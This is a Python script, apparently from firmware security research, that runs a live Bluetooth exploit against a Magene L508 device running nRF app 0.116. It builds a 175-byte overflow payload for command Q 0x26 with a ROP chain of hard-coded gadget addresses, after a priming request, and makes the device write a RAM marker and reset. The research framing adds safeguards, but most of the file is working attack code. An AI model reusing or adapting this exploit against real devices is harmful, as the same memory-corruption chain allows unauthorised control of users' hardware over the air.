#!/usr/bin/env python3
"""Phase D live non-persistent nRF Q 0x26 ROP marker+controlled-reset test.

Sends NO nRF flash writes, NO SVC, NO persistent settings. Uses the offline
verified real-app chain from tools/poc_nrf_rop_reset.py:
  - Q 0x22 priming request 51 22 05 00 01 13 68 (custom AT32 node bytes)
  - Q 0x26 175-byte request with chunk_len=256 overflow payload
  - ROP writes benign RAM marker 0x200068b0 = 0x200068a4, then branches to
    real app reset code 0x2c816 (AIRCR = 0x05FA0004, SYSRESETREQ)

Expected live observation: BLE disconnect, then the same L508 re-advertises
with stock nRF app 0.116. Requires --i-understand. Does not retry on failure.
"""
from __future__ import annotations

import argparse
import asyncio
import hashlib
import os
import struct
import sys
import time

_TOOLS_DIR = os.path.dirname(os.path.abspath(__file__))
if _TOOLS_DIR not in sys.path:
    sys.path.insert(0, _TOOLS_DIR)

from l508_ctl import (  # noqa: E402
    BATTERY_CHAR,
    DIS_FW,
    DIS_HW,
    DIS_SERIAL,
    L508Client,
    MAGENE_CC03,
    connect_l508,
)

Q22_PROBE = bytes.fromhex("51 22 05 00 01 13 68")
WIRE_LEN = 175
WIRE_SHA256 = "b6d15d13b4f0535f7c75e215694c85577fe7560960abaf85d44c7a9d9d496552"

# Must match tools/poc_nrf_rop.py / tools/poc_nrf_rop_reset.py exactly.
BASE = 0x26000
DATA_AREA = 0x20006804
G_DISPATCH = 0x000294de
F_STACKCOPY = 0x0002e30c
G_POP = 0x0002efce
G_WRITE_AND_JUMP = 0x00030cc2
RESET_CODE = 0x0002c816
MARKER_ADDR = DATA_AREA + 0xAC      # 0x200068b0
MARKER_SLOT = DATA_AREA + 0xA0      # 0x200068a4


def build_wire_payload() -> bytes:
    req = bytearray(0xFE)
    req[0] = 0x51
    req[1] = 0x26
    req[2] = (11 + 256) & 0xFF
    req[3] = ((11 + 256) >> 8) & 0xFF
    req[4] = 0x01
    req[5] = 0x33
    req[6] = 0x00
    req[7] = 0x00
    req[8] = 0x01                     # pkt_idx 0x0100
    req[9] = 0x00
    req[10] = 0x01                    # chunk_len 256
    req[26] = 0x00                    # descriptor a=0
    struct.pack_into("<H", req, 28, 0x0000)
    struct.pack_into("<I", req, 34, DATA_AREA + 0x3C)
    struct.pack_into("<I", req, 38, 0x2000677f)
    struct.pack_into("<I", req, 71, F_STACKCOPY | 1)
    struct.pack_into("<H", req, 75, 0x140)
    struct.pack_into("<I", req, 139, 0)
    struct.pack_into("<I", req, 143, G_POP | 1)
    struct.pack_into(
        "<IIIIII", req, 147,
        MARKER_ADDR, MARKER_SLOT, 0, 0, 0, G_WRITE_AND_JUMP | 1,
    )
    struct.pack_into("<I", req, 171, RESET_CODE | 1)
    wire = bytes(req[:WIRE_LEN])
    got = hashlib.sha256(wire).hexdigest()
    if got != WIRE_SHA256:
        raise SystemExit(f"Refusing: payload SHA-256 {got} != offline-verified {WIRE_SHA256}")
    return wire


async def _reconnect_and_verify(args) -> bool:
    deadline = time.monotonic() + args.recover_timeout
    attempt = 0
    while time.monotonic() < deadline:
        attempt += 1
        try:
            client = await connect_l508(args.address, timeout=5.0)
        except SystemExit as e:
            print(f"[recover] attempt {attempt}: {e}", flush=True)
            continue
        except Exception as e:
            print(f"[recover] attempt {attempt}: {e}", flush=True)
            await asyncio.sleep(1.0)
            continue
        try:
            fw = (await client.read_gatt_char(DIS_FW)).decode("utf-8", "replace")
            hw = (await client.read_gatt_char(DIS_HW)).decode("utf-8", "replace")
            serial = (await client.read_gatt_char(DIS_SERIAL)).decode("utf-8", "replace")
            batt = (await client.read_gatt_char(BATTERY_CHAR))[0]
            print(f"[recover] reconnected: FW={fw!r} HW={hw!r} serial={serial} battery={batt}%")
            l508 = L508Client(client)
            await l508.start()
            try:
                r22 = await l508.q_cmd(0x22, b"\x01\x03\x00", timeout=6.0)
                print(f"[recover] Q 0x22 Node 1: {r22.hex(' ')}")
            finally:
                await l508.stop()
            ok = (fw.strip() == "0.116")
            print("[recover] RESULT:", "PASS stock nRF app 0.116 re-advertised" if ok else "FAIL unexpected FW")
            return ok
        finally:
            try:
                await client.disconnect()
            except Exception:
                pass
    print(f"[recover] NO BLE within {args.recover_timeout}s")
    return False


async def _run(args) -> int:
    print(f"[payload] sha256={WIRE_SHA256} len={WIRE_LEN}")
    client = await connect_l508(args.address, args.timeout)
    disconnected = False
    try:
        l508 = L508Client(client)
        await l508.start()
        try:
            batt = (await client.read_gatt_char(BATTERY_CHAR))[0]
            fw = (await client.read_gatt_char(DIS_FW)).decode("utf-8", "replace")
            print(f"[pre] FW={fw!r} battery={batt}%")
            if batt < args.min_battery:
                print(f"STOP: battery {batt}% < {args.min_battery}%", flush=True)
                return 2
            if fw.strip() != "0.116":
                print(f"STOP: unexpected nRF FW {fw!r}", flush=True)
                return 2

            # 1) Prime response buffer with Q 0x22 node 1 (read-only).
            while not l508.cc03_q.empty():
                l508.cc03_q.get_nowait()
            print(f"[send] Q 0x22 priming: {Q22_PROBE.hex(' ')}")
            await client.write_gatt_char(MAGENE_CC03, Q22_PROBE, response=True)
            resp = await asyncio.wait_for(l508.cc03_q.get(), timeout=6.0)
            print(f"[recv] {resp.hex(' ')}")
            if len(resp) < 17 or resp[0] != 0x51 or resp[1] != 0x22 or resp[7] != 0:
                print("STOP: priming response unexpected", flush=True)
                return 2
            r4 = struct.unpack_from("<I", resp, 5)[0]
            lr = struct.unpack_from("<I", resp, 9)[0]
            if r4 != 0x20006813 or lr != 0x000294DF or resp[8] != 0x20 or resp[9:13] != bytes.fromhex("df 94 02 00"):
                print(f"STOP: priming mapping mismatch r4=0x{r4:08x} lr=0x{lr:08x}", flush=True)
                return 2

            # 2) Immediately send Q 0x26 overflow payload (no intervening commands).
            wire = build_wire_payload()
            print(f"[send] Q 0x26 reset-chain payload ({len(wire)} B)")
            try:
                await client.write_gatt_char(MAGENE_CC03, wire, response=True)
                print("[send] Q 0x26 write returned", flush=True)
            except Exception as e:
                print(f"[send] Q 0x26 write raised: {e}", flush=True)

            # 3) Expect controlled reset => BLE disconnect. Never retry on failure.
            deadline = time.monotonic() + args.disconnect_timeout
            while time.monotonic() < deadline and client.is_connected:
                await asyncio.sleep(0.05)
            disconnected = not client.is_connected
            print(f"[wait] BLE disconnected={disconnected} after {args.disconnect_timeout - max(0.0, deadline - time.monotonic()):.2f}s", flush=True)
            if not disconnected:
                print("STOP: no BLE disconnect within timeout; do not retry.", flush=True)
                return 2
        finally:
            try:
                await l508.stop()
            except Exception:
                pass
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass

    if not disconnected:
        return 2
    ok = await _reconnect_and_verify(args)
    return 0 if ok else 3


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--address", help="BLE address/UUID (optional; auto-discovers L508)")
    ap.add_argument("--timeout", type=float, default=8.0)
    ap.add_argument("--min-battery", type=int, default=30)
    ap.add_argument("--disconnect-timeout", type=float, default=12.0)
    ap.add_argument("--recover-timeout", type=float, default=45.0)
    ap.add_argument("--i-understand", action="store_true", required=True)
    args = ap.parse_args()
    return asyncio.run(_run(args))


if __name__ == "__main__":
    raise SystemExit(main())
